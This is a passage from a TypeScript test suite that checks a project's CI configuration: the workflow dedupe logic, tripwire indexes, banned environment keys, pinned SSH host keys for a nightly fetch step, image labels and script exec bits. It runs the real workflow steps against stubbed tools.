			expect(resolve({ GITHUB_EVENT_NAME: 'push' })).toBe(''); // no payload, no upstream
			expect(resolve({ DEDALO_CI_AUDIT_BASE: 'HEAD^' })).toBe(''); // not a sha
			expect(resolve({ DEDALO_CI_AUDIT_BASE: 'f'.repeat(40) })).toBe(''); // unfetchable
			// A pull request defers to the one fetched target tip; none → nothing.
			expect(resolve({ GITHUB_BASE_REF: 'master' })).toBe('');
		} finally {
			rmSync(scratch, { recursive: true, force: true });
		}
	});

	/**
	 * Rule 19 — the duplicate-run dedupe may skip only a push whose sha an earlier run
	 * on another branch already PROVED. Executed, not read: the probe step of the real
	 * file runs under bash (`-e`, GitHub's default) with a stub `gh` on PATH that serves
	 * a fixture run listing, and its GITHUB_OUTPUT is the verdict.
	 */
	test('the duplicate-run dedupe skips only a push another branch already verified (rule 19)', () => {
		const files = ['.github/workflows/ci.yml', '.github/workflows/db.yml'] as const;
		const dedupeBlocks = new Map<string, string>();
		for (const rel of files) {
			const src = read(rel);
			const jobs = jobBlocks(src);
			const dedupe = jobs.get('dedupe');
			expect(
				dedupe,
				`${rel}: no \`dedupe\` job — every push of a sha to both landing branches runs the tiers twice`,
			).toBeDefined();
			const block = (dedupe as string).trimEnd();
			dedupeBlocks.set(rel, block);
			const code = block
				.split('\n')
				.map((l) => l.trim())
				.filter((l) => l !== '' && !l.startsWith('#'));
			// Shape: least privilege, no repository code, unconditioned, blocking.
			const scopes = [...block.matchAll(/^ {6}([a-z-]+):\s*(read|write|none)\s*$/gm)].map(
				(m) => `${m[1]}: ${m[2]}`,
			);
			expect(/^ {4}permissions:\s*$/m.test(block), `${rel} dedupe: no job-level permissions`).toBe(
				true,
			);
			expect(scopes, `${rel} dedupe: holds exactly actions: read`).toEqual(['actions: read']);
			for (const [pattern, why] of [
				[
					/^(?:-\s+)?uses:/,
					'runs an action (a checkout would execute repository code with the actions token)',
				],
				[/^(?:-\s+)?if:/, 'is conditioned — a skipped dedupe skips every tier with it'],
				[/^needs:/, 'needs another job'],
				[/^(?:-\s+)?continue-on-error:/, 'tolerates its own failure'],
			] as const) {
				expect(
					code.filter((l) => pattern.test(l)),
					`${rel} dedupe ${why}`,
				).toEqual([]);
			}
			expect(block).toMatch(/^ {6}skip:\s*\$\{\{\s*steps\.probe\.outputs\.skip\s*\}\}\s*$/m);
			// Every other job waits for it (its if: is leg F's to evaluate).
			for (const [id, other] of jobs) {
				if (id === 'dedupe') continue;
				const needs = other.match(/^ {4}needs:\s*(.*)$/m)?.[1] ?? '';
				expect(
					/(^|[\s[,])dedupe([\s\],]|$)/.test(needs),
					`${rel} job '${id}' does not need dedupe — it runs on a sha another run already proved`,
				).toBe(true);
			}
			// Push runs are grouped by sha and never cancelled (the second landing branch's
			// run QUEUES, so the probe sees the first one's conclusion); PRs keep ref +
			// cancel; every other event (a dispatch) is keyed by its OWN run id — sharing
			// the sha group, a newly queued run would EVICT the pending push run, whatever
			// cancel-in-progress says.
			const prefix = rel.includes('ci.yml') ? 'ci' : 'db';
			expect(
				src,
				`${rel}: the concurrency key must be ref for a PR, sha for a push and the run id for anything else`,
			).toContain(
				`concurrency:\n  group: ${prefix}-\${{ github.event_name == 'pull_request' && github.ref || github.event_name == 'push' && github.sha || github.run_id }}\n  cancel-in-progress: \${{ github.event_name == 'pull_request' }}\n`,
			);
		}
		expect(
			dedupeBlocks.get(files[1]),
			'the dedupe job differs between ci.yml and db.yml — one decision, two copies (Actions has no anchors): change both together',
		).toBe(dedupeBlocks.get(files[0]));

		// The probe, executed. Extract the `run: |` body of the probe step, dedented.
		const block = dedupeBlocks.get(files[0]) as string;
		const lines = block.split('\n');
		const at = lines.findIndex((l) => /^ {8}run: \|\s*$/.test(l));
		expect(at, 'dedupe: the probe step has no `run: |` block').toBeGreaterThan(-1);
		const body: string[] = [];
		for (const l of lines.slice(at + 1)) {
			if (l.trim() !== '' && !l.startsWith('          ')) break;
			body.push(l.slice(10));
		}
		const script = body.join('\n');
		// The stub serves `gh api … --jq <filter>` by EMULATING the probe's projection; a
		// probe that changes its filter is red here until the stub learns it — loud, never
		// a stub silently answering a question it was not asked.
		const PROJECTION =
			'.workflow_runs[] | [.id, .head_sha, .event, .conclusion, .head_branch] | @tsv';
		expect(script, 'the probe projection changed — teach the stub below').toContain(
			`--jq '${PROJECTION}'`,
		);

		const scratch = mkdtempSync(join(tmpdir(), 'dedalo-dedupe-'));
		try {
			const bin = join(scratch, 'bin');
			Bun.spawnSync(['mkdir', '-p', bin]);
			writeFileSync(
				join(bin, 'gh'),
				[
					'#!/usr/bin/env bash',
					'echo "$*" >> "$STUB_LOG"',
					'[ -n "${STUB_FAIL:-}" ] && exit 1',
					'[ "$1" = api ] || exit 9',
					'case "$2" in',
					'  "repos/o/r/actions/runs/500") [ "$3" = --jq ] && [ "$4" = .workflow_id ] || exit 9; echo 77 ;;',
					'  "repos/o/r/actions/workflows/77/runs?head_sha=$GITHUB_SHA&"*)',
					`    [ "$3" = --jq ] && [ "$4" = '${PROJECTION}' ] || exit 9; cat "$STUB_RUNS" ;;`,
					'  *) exit 9 ;;',
					'esac',
					'',
				].join('\n'),
				{ mode: 0o755 },
			);
			const SHA = 'a'.repeat(40);
			const run = (event: string, rows: string[][], fail = false) => {
				const tag = Math.random().toString(36).slice(2);
				const out = join(scratch, `out-${tag}`);
				const log = join(scratch, `log-${tag}`);
				const runs = join(scratch, `runs-${tag}`);
				writeFileSync(out, '');
				writeFileSync(log, '');
				writeFileSync(runs, rows.map((r) => `${r.join('\t')}\n`).join(''));
				const r = Bun.spawnSync(['bash', '-e', '-c', script], {
					env: {
						PATH: `${bin}:${process.env.PATH}`,
						GITHUB_EVENT_NAME: event,
						GITHUB_REPOSITORY: 'o/r',
						GITHUB_RUN_ID: '500',
						GITHUB_SHA: SHA,
						GITHUB_REF_NAME: 'v7',
						GITHUB_OUTPUT: out,
						GH_TOKEN: 'x',
						STUB_LOG: log,
						STUB_RUNS: runs,
						...(fail ? { STUB_FAIL: '1' } : {}),
					},
					stdout: 'pipe',
					stderr: 'pipe',
				});
				expect(r.exitCode, `probe exited ${r.exitCode}: ${r.stderr.toString()}`).toBe(0);
				return { output: readFileSync(out, 'utf8'), calls: readFileSync(log, 'utf8') };
			};
			const proved = ['400', SHA, 'push', 'success', 'master'];
			const skip = (event: string, rows: string[][], fail = false) => run(event, rows, fail).output;

			// The one skip: a push run on another branch concluded success.
			expect(skip('push', [proved])).toBe('skip=true\n');
			expect(skip('push', [['450', SHA, 'push', 'failure', 'master'], proved])).toBe('skip=true\n');
			// ORDER-INDEPENDENT: runs of one sha are serialized, so whichever was admitted
			// second defers to the first's success — a higher run id included. A run-id
			// guard would make the dedupe depend on admission order (undocumented) and run
			// the tiers twice whenever GitHub admitted the higher id first.
			expect(skip('push', [['600', SHA, 'push', 'success', 'master']]), 'a later run id').toBe(
				'skip=true\n',
			);
			// Never for another event — and the API is not even asked.
			for (const event of ['pull_request', 'workflow_dispatch', 'schedule']) {
				const r = run(event, [proved]);
				expect(r.output, event).toBe('skip=false\n');
				expect(r.calls, event).toBe('');
			}
			// Never on a run that proves nothing about THIS sha from ANOTHER branch.
			for (const [why, row] of [
				['the same branch', ['400', SHA, 'push', 'success', 'v7']],
				['a red run', ['400', SHA, 'push', 'failure', 'master']],
				['a run still going', ['400', SHA, 'push', '', 'master']],
				['another sha', ['400', 'b'.repeat(40), 'push', 'success', 'master']],
				['a pull-request run', ['400', SHA, 'pull_request', 'success', 'master']],
			] as const) {
				expect(skip('push', [[...row]]), why).toBe('skip=false\n');
			}
			expect(skip('push', [])).toBe('skip=false\n');
			// Fail OPEN: an API error runs the tiers.
			expect(skip('push', [proved], true)).toBe('skip=false\n');
		} finally {
			rmSync(scratch, { recursive: true, force: true });
		}
	});

	test('hermetic.sh tripwires are a subset of verify.ts TRIPWIRES', () => {
		const verify = new Set(verifyTripwires());
		for (const t of hermeticTripwires()) {
			expect(verify.has(t), `hermetic.sh runs ${t} which verify.ts TRIPWIRES does not list`).toBe(
				true,
			);
		}
	});

	test('verify.ts TRIPWIRES equals the engineering/TRIPWIRES.md index exactly', () => {
		expect([...verifyTripwires()].sort()).toEqual([...ledgerTripwires()].sort());
	});

	// Rule 10 — the index describes what each gate ASSERTS, never how it is doing.
	test('no TRIPWIRES.md row narrates a transient red/failing state as a standing fact', () => {
		const src = read('engineering/TRIPWIRES.md');
		const rows = [...src.matchAll(/^\| (test\/[^\s|]+\.test\.ts) \|.*$/gm)].map(
			(m) => [m[1] as string, m[0] as string] as const,
		);
		// Anti-vacuity: the same grammar rule 4 parses — if it drifted, this rule
		// would otherwise scan zero rows and pass having read nothing.
		expect(
			rows.length,
			'engineering/TRIPWIRES.md: the row grammar changed and this rule is now scanning nothing',
		).toBe(ledgerTripwires().length);
		const offenders = rows.flatMap(([path, row]) =>
			findStatusProse(row).map((excerpt) => `${path}: “${excerpt}”`),
		);
		expect(
			offenders,
			'A TRIPWIRES.md row is where a RULE lives, never where its current state lives. Transient state — a gate that is not green at some moment, the files it is over on — belongs in rewrite/LEDGER.md (gitignored, not on a clone) or in the commit message of the change that opened it; narrating it in the index makes that state read as the expected condition and trains the regeneration reflex the ratchets exist to prevent. It is also never load-bearing: rule 4 parses only the first column, and scripts/verify.ts has no allowlist. Fix the gate (or take the deliberate, reviewed regression path its own message names), then DELETE the narration — keep the general rule wording around it, which is usually correct. Each line quotes the offending excerpt:\n  ' +
				offenders.join('\n  '),
		).toEqual([]);
	});

	test('every tripwire file listed anywhere actually exists', async () => {
		for (const t of new Set([
			...verifyTripwires(),
			...hermeticTripwires(),
			...dbTierTripwires(),
			...ledgerTripwires(),
		])) {
			expect(await Bun.file(join(repoRoot, t)).exists(), `${t} listed but missing on disk`).toBe(
				true,
			);
		}
	});

	test('no CI definition names DEDALO_CI_SKIP_ADVISORY — the retired desk skip stays retired', () => {
		// The key skipped db_tier.sh's unit stage while that stage could not fail its tier.
		// Since 2026-10-02 it is BLOCKING and nothing reads the key (ci_local_native §6 holds
		// the tier scripts, compose and the CLI); a host setting it again would be a stale
		// skip waiting for a reader to come back.
		const hosts = [...allWorkflows, { rel: '.gitlab-ci.yml', src: read('.gitlab-ci.yml') }];
		expect(hosts.length).toBeGreaterThan(2);
		expect(
			hosts.filter(({ src }) => src.includes('DEDALO_CI_SKIP_ADVISORY')).map(({ rel }) => rel),
		).toEqual([]);
	});

	test('no CI definition names DEDALO_CI_{UNIT,PARITY}_RECORD_* — a runner checks the baselines, never writes them', () => {
		// db_tier.sh's unit and parity stages turn into the baseline WRITERS under these keys
		// (`ci:local --docker --record-unit-baseline` / `--record-parity-baseline` only;
		// ci_local_native executes both branches). A workflow setting one would rewrite the
		// baseline it is meant to check, green.
		const RECORD_KEY = /DEDALO_CI_(?:UNIT|PARITY)_RECORD/;
		const hosts = [...allWorkflows, { rel: '.gitlab-ci.yml', src: read('.gitlab-ci.yml') }];
		expect(hosts.length).toBeGreaterThan(2);
		expect(hosts.filter(({ src }) => RECORD_KEY.test(src)).map(({ rel }) => rel)).toEqual([]);
		// The keys the rule scans for are the ones the tier reads (a rename blinds it).
		const dbTier = read('scripts/ci/db_tier.sh');
		expect(dbTier).toContain('${DEDALO_CI_UNIT_RECORD_OUT:-}');
		expect(dbTier).toContain('${DEDALO_CI_PARITY_RECORD_OUT:-}');
		// Control: the scan sees a planted workflow line of either kind.
		expect(RECORD_KEY.test('env:\n  DEDALO_CI_UNIT_RECORD_OUT: /tmp\n')).toBe(true);
		expect(RECORD_KEY.test('env:\n  DEDALO_CI_PARITY_RECORD_OUT: /tmp\n')).toBe(true);
	});

	/**
	 * Rule 20 — THE INTERNAL DOWNGRADE HAS A NIGHTLY HOME (2026-10-10).
	 *
	 * scripts/hooks/pre-push gates a push to the internal remote (gitdedalo, identified by
	 * URL) hermetic-only. That is honest only while nightly.yml's `full_gate` job runs the
	 * full gate on gitdedalo/master every night, fails the run when it is red, reports it in
	 * the ci-nightly issue with the sha, and reaches the remote with a pinned host key. The
	 * judge is `internalDowngradeFaults`; the fetch step is EXECUTED below with stubbed
	 * git / ssh-keyscan: without its secrets it must SKIP LOUDLY (exit 0, state=skipped, the
	 * three names); with them it must pin the host key from the secret, never keyscan, and
	 * leave no key file behind.
	 */
	test('the hook’s internal hermetic-only downgrade has a nightly full-gate home that fails, reports and pins the host (rule 20)', () => {
		const hook = read('scripts/hooks/pre-push');
		const nightly = read('.github/workflows/nightly.yml');
		expect(
			hookInternalIds(hook).length,
			'anti-vacuity: the hook has no internal identity',
		).toBeGreaterThan(0);
		expect(internalDowngradeFaults(hook, nightly)).toEqual([]);

		const plant = (from: string | RegExp, to: string) => {
			const mutated = nightly.replace(from, to);
			expect(mutated, `control did not apply: ${String(from)}`).not.toBe(nightly);
			return internalDowngradeFaults(hook, mutated).join('\n');
		};
		expect(internalDowngradeFaults(hook, null).join()).toContain('does not exist');
		expect(plant(/^ {2}full_gate:$/m, '  other_gate:')).toContain('no `full_gate` job');
		expect(
			plant(/(ci:local --docker --hermetic) --db( --instance --ref "\$SHA")/, '$1$2'),
		).toContain('lacks --db');
		expect(plant(/(--hermetic --db) --instance( --ref "\$SHA")/, '$1$2')).toContain(
			'lacks --instance',
		);
		// The LAST `exit "$RC"` is full_gate's (check carries the audit's the same way).
		expect(plant(/run: exit "\$RC"(?![\s\S]*run: exit "\$RC")/, 'run: echo "$RC"')).toContain(
			'not carried',
		);
		expect(plant(/^( {4}environment: gitdedalo-nightly)$/m, '$1\n    if: false')).toContain(
			'job-level `if:`',
		);
		expect(plant(/StrictHostKeyChecking=yes/, 'StrictHostKeyChecking=accept-new')).toContain(
			'StrictHostKeyChecking',
		);
		expect(
			plant(
				/^( {10}mkdir -m 700 .*)$/m,
				'$1\n          ssh-keyscan host >> "$ssh_dir/known_hosts"',
			),
		).toContain('ssh-keyscan');
		expect(
			plant(
				'needs: [check, image_pin, cosign_pin, full_gate]',
				'needs: [check, image_pin, cosign_pin]',
			),
		).toContain('does not need full_gate');
		// A hook with no internal identity owes no nightly.
		expect(
			internalDowngradeFaults(
				hook.replace(/^INTERNAL_REMOTE_IDS='[^']*'$/m, "INTERNAL_REMOTE_IDS=''"),
				null,
			),
		).toEqual([]);

		// EXECUTED: the fetch step.
		const fetch = stepRunBlock(jobBlocks(nightly).get('full_gate') ?? '', 'fetch');
		expect(fetch, 'full_gate has no `id: fetch` step with a `run: |` block').not.toBeNull();
		const scratch = mkdtempSync(join(tmpdir(), 'dedalo-nightly-fetch-'));
		try {
			const bin = join(scratch, 'bin');
			const runnerTemp = join(scratch, 'rt');
			for (const dir of [bin, runnerTemp]) Bun.spawnSync(['mkdir', '-p', dir]);
			const log = join(scratch, 'calls.log');
			writeFileSync(
				join(bin, 'git'),
				[
					'#!/bin/bash',
					`printf 'git %s\\n' "$*" >> '${log}'`,
					'if [ "$1" = fetch ]; then',
					`  printf 'ssh %s\\n' "$GIT_SSH_COMMAND" >> '${log}'`,
					'  kh="$(printf "%s" "$GIT_SSH_COMMAND" | sed -n "s/.*UserKnownHostsFile=\\([^ ]*\\).*/\\1/p")"',
					`  printf 'kh %s\\n' "$(cat "$kh")" >> '${log}'`,
					'  exit "${STUB_FETCH_CODE:-0}"',
					'fi',
					'if [ "$1" = rev-parse ]; then echo 0123456789abcdef0123456789abcdef01234567; fi',
					'exit 0',
					'',
				].join('\n'),
				{ mode: 0o755 },
			);
			writeFileSync(join(bin, 'ssh-keyscan'), `#!/bin/sh\necho keyscan >> '${log}'\n`, {
				mode: 0o755,
			});
			const runFetch = (env: Record<string, string>) => {
				const out = join(scratch, `out-${Math.random().toString(36).slice(2)}`);
				writeFileSync(out, '');
				rmSync(join(runnerTemp, 'gitdedalo-ssh'), { recursive: true, force: true });
				rmSync(log, { force: true });
				const r = Bun.spawnSync(['bash', '-c', fetch as string], {
					cwd: scratch,
					env: {
						PATH: `${bin}:/usr/bin:/bin`,
						RUNNER_TEMP: runnerTemp,
						GITHUB_OUTPUT: out,
						...env,
					},
					stdout: 'pipe',
					stderr: 'pipe',
				});
				return {
					code: r.exitCode,
					stdout: r.stdout.toString(),
					outputs: readFileSync(out, 'utf8'),
					calls: existsSync(log) ? readFileSync(log, 'utf8') : '',
				};
			};
			// (1) no secrets → loud skip, exit 0, every missing name said, nothing fetched.
			const skipped = runFetch({});
			expect(skipped.code).toBe(0);
			expect(skipped.outputs).toContain('state=skipped');
			for (const name of NIGHTLY_SECRETS) expect(skipped.outputs).toContain(name);
			expect(skipped.stdout).toContain('::error title=full gate NOT RUN::');
			expect(skipped.calls).not.toContain('git fetch');
			// (2) one secret missing is still a skip that names it.
			const partial = runFetch({ GITDEDALO_DEPLOY_KEY: 'k', GITDEDALO_URL: 'ssh://x/y' });
			expect(partial.outputs).toContain('state=skipped');
			expect(partial.outputs).toContain('GITDEDALO_KNOWN_HOSTS');
			// (3) all secrets → the pinned host line is THE known_hosts, strict, no keyscan,
			// the gated sha recorded, and no key file survives the step.
			const secrets = {
				GITDEDALO_DEPLOY_KEY:
					'-----BEGIN OPENSSH PRIVATE KEY-----\nstub\n-----END OPENSSH PRIVATE KEY-----',
				GITDEDALO_KNOWN_HOSTS: '[pinned.example]:2222 ssh-ed25519 AAAAstub',
				GITDEDALO_URL: 'ssh://git@pinned.example:2222/srv/repo.git',
			};
			const ran = runFetch(secrets);
			expect(ran.code).toBe(0);
			expect(ran.outputs).toContain('state=ran');
			expect(ran.outputs).toContain('sha=0123456789abcdef0123456789abcdef01234567');
			expect(ran.calls).toContain('kh [pinned.example]:2222 ssh-ed25519 AAAAstub');
			expect(ran.calls).toMatch(/StrictHostKeyChecking=yes/);
			expect(ran.calls).toMatch(/GlobalKnownHostsFile=\/dev\/null/);
			expect(ran.calls).not.toContain('keyscan');
			expect(ran.calls).toContain(
				'git checkout --quiet --detach 0123456789abcdef0123456789abcdef01234567',
			);
			expect(existsSync(join(runnerTemp, 'gitdedalo-ssh'))).toBe(false);
			// (4) a refused fetch is RED (exit 1, state=failed), never a skip.
			const refused = runFetch({ ...secrets, STUB_FETCH_CODE: '128' });
			expect(refused.code).toBe(1);
			expect(refused.outputs).toContain('state=failed');
			expect(existsSync(join(runnerTemp, 'gitdedalo-ssh'))).toBe(false);
		} finally {
			rmSync(scratch, { recursive: true, force: true });
		}
	});

	/**
	 * ACCIDENTAL-EDIT TRIPWIRE for the suite-building tier caps. This pins the
	 * numbers; it does NOT prove a cap fits the work (a tier can outgrow a cap
	 * while this stays green) and it must not stop a measured re-pin DOWN after
	 * sharding. The values: db 120 (owner ruling 2026-12-09: green runs 74–81 min,
	 * two runs cancelled at the old 90 after their unit + parity verdicts), instance 120
	 * (provisional: the 2026-11-03 full-stage run took 48 min; the 2026-11-04
	 * run was cancelled at 60 at the end of the root persona's last journey — a
	 * ~3x excursion whose cause is unestablished). A re-pin changes the number
	 * HERE with its measurement; the fit itself is the run's `TOOK` lines.
	 */
	test('the suite-building tier caps are pinned to their measured values', () => {
		const workflow = Bun.YAML.parse(read('.github/workflows/db.yml')) as {
			jobs: Record<string, { 'timeout-minutes'?: number }>;
		};
		expect(
			workflow.jobs.db?.['timeout-minutes'],
			'db job timeout-minutes — green runs 74–81 min, two cancelled at 90 after no drift; 120 is the current cap',
		).toBe(120);
		expect(
			workflow.jobs.instance?.['timeout-minutes'],
			'instance job timeout-minutes — 120 is provisional; re-pin from the TOOK lines of a complete run',
		).toBe(120);
	});
});

describe('the official image (image-release.yml) is labelled from deploy/dedalo-image-lib.sh', () => {
	// Campaign 3c D6, second half: the OFFICIAL image (image-release.yml) said less than a local
	// build — no url/description/licenses, so it inherited the base image's. Its labels must be fed
	// from the SAME lib (one source), measured by EXECUTING the workflow's own step, never a copy.
	test('the release workflow labels the official image with the SAME source/url/description/licenses as a local build, fed from the lib', () => {
		type Step = { id?: string; uses?: string; run?: string; with?: Record<string, string> };
		const workflow = Bun.YAML.parse(
			readFileSync(join(repoRoot, '.github', 'workflows', 'image-release.yml'), 'utf8'),
		) as { jobs: { build: { steps: Step[] } } };
		const steps = workflow.jobs.build.steps;
		const buildAt = steps.findIndex((step) => step.uses?.startsWith('docker/build-push-action@'));
		expect(buildAt).toBeGreaterThan(-1);
		const labelLines = String(steps[buildAt]?.with?.labels ?? '')
			.split('\n')
			.map((line) => line.trim());
		const libAt = steps.findIndex((step) =>
			/\. deploy\/dedalo-image-lib\.sh\b/.test(step.run ?? ''),
		);
		expect(libAt, 'a build step sources deploy/dedalo-image-lib.sh').toBeGreaterThan(-1);
		expect(libAt, 'before the build').toBeLessThan(buildAt);
		const libStep = steps[libAt] as Step;
		expect(libStep.id).toBeTruthy();

		// Run the step exactly as the runner would (bash, the checkout as cwd, a GITHUB_OUTPUT file).
		const scratch = mkdtempSync(join(tmpdir(), 'dedalo-release-labels-'));
		try {
			const output = join(scratch, 'output');
			writeFileSync(output, '');
			const stepScript = libStep.run as string;
			const run = Bun.spawnSync(['bash', '-e', '-c', stepScript], {
				cwd: repoRoot,
				env: { PATH: process.env.PATH ?? '', GITHUB_OUTPUT: output },
			});
			expect(run.exitCode, run.stderr.toString()).toBe(0);
			const outputs = new Map(
				readFileSync(output, 'utf8')
					.split('\n')
					.filter(Boolean)
					.map((line) => [line.slice(0, line.indexOf('=')), line.slice(line.indexOf('=') + 1)]),
			);
			const local = Bun.spawnSync([
				'bash',
				'-c',
				`. "${join(repoRoot, 'deploy', 'dedalo-image-lib.sh')}" && dedalo_image_labels "$1"`,
				'labels',
				repoRoot,
			])
				.stdout.toString()
				.split('\n');
			for (const key of ['source', 'url', 'description', 'licenses']) {
				const prefix = `org.opencontainers.image.${key}=`;
				// the label is the step's output — never a literal copy that could drift from the lib
				expect(
					labelLines.filter((line) => line.startsWith(prefix)),
					key,
				).toEqual([`${prefix}\${{ steps.${libStep.id}.outputs.${key} }}`]);
				const localValue = local.find((line) => line.startsWith(prefix))?.slice(prefix.length);
				expect(outputs.get(key) ?? '', key).not.toBe('');
				expect(outputs.get(key), key).toBe(localValue as string);
			}
		} finally {
			rmSync(scratch, { recursive: true, force: true });
		}
	});
});

/**
 * Rule 15b, upload side (GitHub): the faults of ci.yml's `hermetic` job against "its logs
 * survive a red tier" — a SHA-pinned `actions/upload-artifact` step AFTER the step running
 * `bash scripts/ci/hermetic.sh`, carrying `if: always()` and `path: ci-logs/hermetic`.
 * Empty = holds.
 */
function githubLogUploadFaults(yml: string): string[] {
	const job = /^ {2}hermetic:\n([\s\S]*?)(?=^ {2}[A-Za-z0-9_-]+:\s*$|(?![\s\S]))/m.exec(yml)?.[1];
	if (job === undefined) return ['no `hermetic` job'];
	const starts = [...job.matchAll(/^ {6}- /gm)].map((m) => m.index as number);
	const steps = starts.map((a, i) => job.slice(a, starts[i + 1] ?? job.length));
	const tierAt = steps.findIndex((step) =>
		/^ {6}(?:- | {2})run: bash scripts\/ci\/hermetic\.sh\s*$/m.test(step),
	);
	if (tierAt === -1) return ['no step runs `bash scripts/ci/hermetic.sh`'];
	const keeps = steps
		.slice(tierAt + 1)
		.filter((step) => /^ {6}(?:- | {2})uses: actions\/upload-artifact@[0-9a-f]{40}\b/m.test(step));
	if (keeps.length === 0) return ['no SHA-pinned upload-artifact step after the tier step'];
	const good = keeps.some(
		(step) =>
			/^ {6}(?:- | {2})if: always\(\)\s*$/m.test(step) &&
			/^ {10}path: ci-logs\/hermetic\s*$/m.test(step),
	);
	return good ? [] : ['the upload after the tier lacks `if: always()` or `path: ci-logs/hermetic`'];
}

/**
 * Rule 15b, upload side (GitLab): the faults of the top-level `hermetic` job — its
 * before_script points DEDALO_CI_LOG_DIR into the clone, and `artifacts:` keeps
 * `ci-logs/hermetic/` with `when: always`. Empty = holds.
 */
function gitlabLogArtifactFaults(yml: string): string[] {
	const job = /^hermetic:\n([\s\S]*?)(?=^[^\s#]|(?![\s\S]))/m.exec(yml)?.[1];
	if (job === undefined) return ['no `hermetic` job'];
	const faults: string[] = [];
	if (!/^ {4}- export DEDALO_CI_LOG_DIR="\$CI_PROJECT_DIR\/ci-logs"\s*$/m.test(job))
		faults.push('before_script does not export DEDALO_CI_LOG_DIR into $CI_PROJECT_DIR');
	const artifacts = /^ {2}artifacts:\n((?: {4,}.*\n|\s*#.*\n)*)/m.exec(job)?.[1];
	if (artifacts === undefined) return [...faults, 'no `artifacts:`'];
	if (!/^ {4}when: always\s*$/m.test(artifacts)) faults.push('artifacts lack `when: always`');
	if (!/^ {6}- ci-logs\/hermetic\/?\s*$/m.test(artifacts))
		faults.push('artifacts do not keep `ci-logs/hermetic/`');
	return faults;
}

// EXEC BIT (W12 final review #10): a scripts/ci/*.sh someone RUNS keeps its exec bit
// in the index (505f33f2bb dropped hermetic.sh's to 100644 unnoticed: CI spells
// `bash …`, a developer running `./scripts/ci/hermetic.sh` was refused). A script
// another one `source`s is a library and may stay 100644. Read from the INDEX —
// the mode git commits — never the working tree's stat.
describe('scripts/ci shell scripts keep their exec bit', () => {
	/** paths that must be 100755: shebang'd, not sourced by another CI script */
	const mustBeExecutable = (scripts: { path: string; text: string }[]): string[] => {
		const sourced = new Set<string>();
		for (const { text } of scripts)
			for (const m of text.matchAll(/^\s*(?:source|\.)\s+(scripts\/ci\/[A-Za-z0-9_.-]+\.sh)\b/gm))
				sourced.add(m[1] as string);
		return scripts
			.filter(({ path, text }) => text.startsWith('#!') && !sourced.has(path))
			.map(({ path }) => path);
	};

	test('control: a sourced library is exempt, a run script is not', () => {
		expect(
			mustBeExecutable([
				{ path: 'scripts/ci/run.sh', text: '#!/usr/bin/env bash\nsource scripts/ci/lib.sh\n' },
				{ path: 'scripts/ci/lib.sh', text: '#!/usr/bin/env bash\nX=1\n' },
				{ path: 'scripts/ci/frag.sh', text: 'X=1\n' },
			]),
		).toEqual(['scripts/ci/run.sh']);
	});

	test('every run script is 100755 in the index', () => {
		const listed = Bun.spawnSync(['git', 'ls-files', '-s', '--', 'scripts/ci/*.sh'], {
			cwd: repoRoot,
			stdout: 'pipe',
		});
		const modes = new Map<string, string>();
		for (const line of new TextDecoder().decode(listed.stdout).split('\n').filter(Boolean)) {
			const [meta, path] = line.split('\t');
			modes.set(path as string, (meta as string).split(' ')[0] as string);
		}
		expect(modes.size).toBeGreaterThan(5);
		const scripts = [...modes.keys()].map((path) => ({ path, text: read(path) }));
		const runnable = mustBeExecutable(scripts);
		expect(runnable).toContain('scripts/ci/hermetic.sh');
		const wrong = runnable.filter((path) => modes.get(path) !== '100755');
		expect(wrong, 'chmod: git update-index --chmod=+x <path>').toEqual([]);
	});
});
